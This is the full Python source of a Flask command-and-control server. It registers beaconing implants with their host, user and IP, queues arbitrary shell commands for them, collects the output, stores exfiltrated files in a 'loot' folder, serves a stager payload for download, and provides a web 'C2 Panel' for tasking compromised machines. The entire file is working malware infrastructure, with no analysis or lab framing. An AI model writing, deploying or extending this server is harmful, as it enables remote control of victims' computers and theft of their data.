#!/usr/bin/env python3
import argparse, base64, json, os, time, threading, hashlib, secrets
from flask import Flask, request, jsonify, render_template_string, Response

app = Flask(__name__)
LOCK = threading.Lock()
AGENTS = {}
TASKS = {}
RESULTS = {}
LOOT = {}
LOOT_DIR = os.path.abspath("loot")
os.makedirs(LOOT_DIR, exist_ok=True)
TASK_MAX_AGE = 600

API_KEY_FILE = os.path.join(LOOT_DIR, ".api_key")
if os.environ.get("SPY_API_KEY"):
    API_KEY = os.environ["SPY_API_KEY"]
elif os.path.exists(API_KEY_FILE):
    API_KEY = open(API_KEY_FILE).read().strip()
else:
    API_KEY = secrets.token_hex(32)
    with open(API_KEY_FILE, "w") as f:
        f.write(API_KEY)
    os.chmod(API_KEY_FILE, 0o600)
print("[*] API key: %s" % API_KEY)

STAGER_PATH = os.path.join(LOOT_DIR, ".stager.bin")


def _tid():
    return "%x" % int(time.time() * 1000)


def _cleanup_expired():
    now = time.time()
    with LOCK:
        for aid in list(TASKS.keys()):
            TASKS[aid] = [
                t for t in TASKS[aid]
                if now - t.get("ts", now) < TASK_MAX_AGE
            ]
            if not TASKS[aid]:
                del TASKS[aid]


@app.before_request
def _check_auth():
    p = request.path
    if p in ("/beacon", "/result", "/upload", "/stager", "/ui/task"):
        return
    if p == "/":
        if request.args.get("key") == API_KEY:
            return
        return jsonify({"error": "unauthorized — use /?key=<api_key>"}), 401
    if request.headers.get("X-API-Key") == API_KEY:
        return
    return jsonify({"error": "unauthorized"}), 401


@app.route("/beacon", methods=["POST"])
def beacon():
    d = request.get_json(force=True, silent=True) or {}
    aid = d.get("id")
    if not aid:
        return jsonify({"error": "no id"}), 400
    _cleanup_expired()
    with LOCK:
        AGENTS[aid] = {
            "id": aid, "host": d.get("host"), "user": d.get("user"),
            "os": d.get("os"), "ip": d.get("ip"), "arch": d.get("arch"),
            "interval": d.get("interval", 30), "last": time.time(),
        }
        pending = TASKS.get(aid, [])
        TASKS[aid] = []
    return jsonify({"tasks": pending, "interval": AGENTS[aid]["interval"]})


@app.route("/task", methods=["POST"])
def add_task():
    d = request.get_json(force=True, silent=True) or {}
    aid, cmd = d.get("id"), d.get("cmd")
    if not aid or not cmd:
        return jsonify({"error": "id and cmd required"}), 400
    t = {"tid": _tid(), "cmd": cmd, "ts": time.time()}
    with LOCK:
        TASKS.setdefault(aid, []).append(t)
    return jsonify({"ok": True, "task": t})


@app.route("/result", methods=["POST"])
def result():
    d = request.get_json(force=True, silent=True) or {}
    with LOCK:
        RESULTS.setdefault(d.get("id"), []).append(d)
        if len(RESULTS.get(d.get("id", ""), [])) > 500:
            RESULTS[d["id"]] = RESULTS[d["id"]][-500:]
    return jsonify({"ok": True})


@app.route("/upload", methods=["POST"])
def upload():
    d = request.get_json(force=True, silent=True) or {}
    aid = d.get("id") or "unknown"
    name = os.path.basename(d.get("name") or "blob")
    raw = base64.b64decode(d.get("data") or "")
    folder = os.path.join(LOOT_DIR, aid)
    os.makedirs(folder, exist_ok=True)
    path = os.path.join(folder, name)
    with open(path, "wb") as f:
        f.write(raw)
    with LOCK:
        LOOT.setdefault(aid, []).append({
            "name": name, "size": len(raw), "t": time.time(),
            "sha256": hashlib.sha256(raw).hexdigest()[:16]})
    return jsonify({"ok": True, "path": path})


@app.route("/stager", methods=["GET"])
def stager():
    if os.path.exists(STAGER_PATH):
        with open(STAGER_PATH, "rb") as f:
            data = f.read()
        return Response(data, mimetype="application/octet-stream",
                        headers={"Content-Disposition": "inline"})
    agent_py = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "agent.py")
    if os.path.exists(agent_py):
        with open(agent_py, "rb") as f:
            data = f.read()
        return Response(data, mimetype="text/plain")
    return jsonify({"error": "no stager built"}), 404


@app.route("/api/stager", methods=["POST"])
def upload_stager():
    if "file" not in request.files:
        return jsonify({"error": "no file"}), 400
    f = request.files["file"]
    with open(STAGER_PATH, "wb") as out:
        out.write(f.read())
    return jsonify({"ok": True, "size": os.path.getsize(STAGER_PATH)})


PANEL = """
<!doctype html><meta http-equiv="refresh" content="5"><title>C2</title>
<style>body{background:#111;color:#ddd;font:13px monospace;padding:16px}
.a{border:1px solid #333;margin:8px 0;padding:8px}
.k{color:#6cf}</style>
<h2>C2 Panel — agents: {{ agents|length }}</h2>
{% for a in agents %}
<div class="a">
 <b class="k">{{ a.id }}</b> — {{ a.host }} / {{ a.user }} / {{ a.os }} / {{ a.ip }}
 <span style="color:#888">({{ '%.0f'|format(now - a.last) }}s ago)</span>
 <form method="post" action="/ui/task" style="display:inline">
   <input type="hidden" name="id" value="{{ a.id }}">
   <input type="hidden" name="key" value="{{ apikey }}">
   <input name="cmd" placeholder="command" size="50"><button>Send</button>
 </form>
 <div style="color:#888">loot: {{ a.loot|join(', ') or '-' }}</div>
</div>{% endfor %}
"""


@app.route("/")
def index():
    with LOCK:
        agents = []
        for aid, a in AGENTS.items():
            a2 = dict(a)
            a2["loot"] = [x["name"] for x in LOOT.get(aid, [])]
            agents.append(a2)
    return render_template_string(PANEL, agents=agents, now=time.time(),
                                   apikey=API_KEY)


@app.route("/ui/task", methods=["POST"])
def ui_task():
    if request.form.get("key") != API_KEY:
        return ("", 403)
    aid, cmd = request.form.get("id"), request.form.get("cmd")
    if aid and cmd:
        with LOCK:
            TASKS.setdefault(aid, []).append(
                {"tid": _tid(), "cmd": cmd, "ts": time.time()})
    return ("", 302, {"Location": "/?key=%s" % API_KEY})


@app.route("/api/agents")
def api_agents():
    with LOCK:
        agents = []
        for aid, a in AGENTS.items():
            a2 = dict(a)
            a2["loot"] = [x["name"] for x in LOOT.get(aid, [])]
            a2["pending"] = len(TASKS.get(aid, []))
            agents.append(a2)
    return jsonify(agents)


@app.route("/api/results")
def api_results():
    aid = request.args.get("aid")
    with LOCK:
        return jsonify(RESULTS.get(aid, []))


@app.route("/api/loot")
def api_loot():
    aid = request.args.get("aid")
    with LOCK:
        return jsonify(LOOT.get(aid, []))


@app.route("/api/task", methods=["POST"])
def api_task():
    d = request.get_json(force=True, silent=True) or {}
    aid, cmd = d.get("id"), d.get("cmd")
    if not aid or not cmd:
        return jsonify({"error": "id and cmd required"}), 400
    t = {"tid": _tid(), "cmd": cmd, "ts": time.time()}
    with LOCK:
        TASKS.setdefault(aid, []).append(t)
    return jsonify({"ok": True, "task": t})


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--ssl", action="store_true")
    args = ap.parse_args()
    if args.ssl:
        from werkzeug.serving import make_ssl_devcert
        cert, key = make_ssl_devcert("/tmp/c2_cert", host="localhost")
        print("[*] C2 on https://%s:%d" % (args.host, args.port))
        app.run(host=args.host, port=args.port, threaded=True,
                ssl_context=(cert, key))
    else:
        print("[*] C2 on http://%s:%d" % (args.host, args.port))
        app.run(host=args.host, port=args.port, threaded=True)
